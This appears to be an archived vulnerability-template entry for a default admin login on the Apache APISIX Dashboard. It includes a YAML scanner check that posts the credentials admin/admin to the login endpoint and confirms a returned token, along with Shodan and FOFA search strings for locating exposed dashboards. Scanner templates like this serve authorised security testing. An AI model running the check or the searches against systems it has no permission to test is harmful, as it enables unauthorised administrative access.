---
title: 'apisix-default-login: Apache Apisix Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Apisix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/apisix-default-login.yaml
biupoc_url: https://poc.biu.life/ti/5LYzPuF630VE7ZHjTFqXN5gn4veg2La3Cakrm08o7O_iM7_RIOU7eHBfJFlqgwM4qKFcgK4H2IuOOz2-mgrpT4aHVpsl
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
- https://s4e.io/tools/apache-apisix-admin-default-login-scanner
- https://www.tenable.com/plugins/was/114500
- https://github.com/projectdiscovery/nuclei-templates
- https://apisix.apache.org/docs/apisix/admin-api/
- https://blog.frankel.ch/secure-apisix-admin/
- https://github.com/apache/apisix-dashboard/issues/478
- https://www.invicti.com/web-application-vulnerabilities/apache-apisix-default-token-cve-2020-13945-cve-2022-24112
- https://nvd.nist.gov/vuln/detail/cve-2022-24112
- https://apisix.apache.org/blog/2022/02/11/cve-2022-24112/
---

# apisix-default-login: Apache Apisix Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5LYzPuF630VE7ZHjTFqXN5gn4veg2La3Cakrm08o7O_iM7_RIOU7eHBfJFlqgwM4qKFcgK4H2IuOOz2-mgrpT4aHVpsl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Apisix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Apache Apisix default admin login was discovered.shodan: title:"Apache APISIX Dashboard"fofa: title="Apache APISIX Dashboard"

## PoC

```yaml
id: apisix-default-login

info:
  name: Apache Apisix Default Admin Login
  author: pdteam
  severity: high
  verified: true
  description: |-
    An Apache Apisix default admin login was discovered.
    shodan: title:"Apache APISIX Dashboard"
    fofa: title="Apache APISIX Dashboard"
  reference:
    - https://apisix.apache.org/
  tags: apisix,apache,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /apisix/admin/user/login
      headers:
        Content-Type: application/json;charset=UTF-8
      body: |
        {"username":"admin","password":"admin"}
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"data"') &&
      response.body.bcontains(b'"token"') &&
      response.body.bcontains(b'"code":0')
expression: r0()
```

独立文件：[`pocs/2025/2025_apisix-default-login-apache-apisix-default-admin-login.yaml`](../../pocs/2025/2025_apisix-default-login-apache-apisix-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/apisix-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apisix-default-login.yaml
- https://s4e.io/tools/apache-apisix-admin-default-login-scanner
- https://www.tenable.com/plugins/was/114500
- https://github.com/projectdiscovery/nuclei-templates
- https://apisix.apache.org/docs/apisix/admin-api/
- https://blog.frankel.ch/secure-apisix-admin/
- https://github.com/apache/apisix-dashboard/issues/478
- https://www.invicti.com/web-application-vulnerabilities/apache-apisix-default-token-cve-2020-13945-cve-2022-24112
- https://nvd.nist.gov/vuln/detail/cve-2022-24112
- https://apisix.apache.org/blog/2022/02/11/cve-2022-24112/
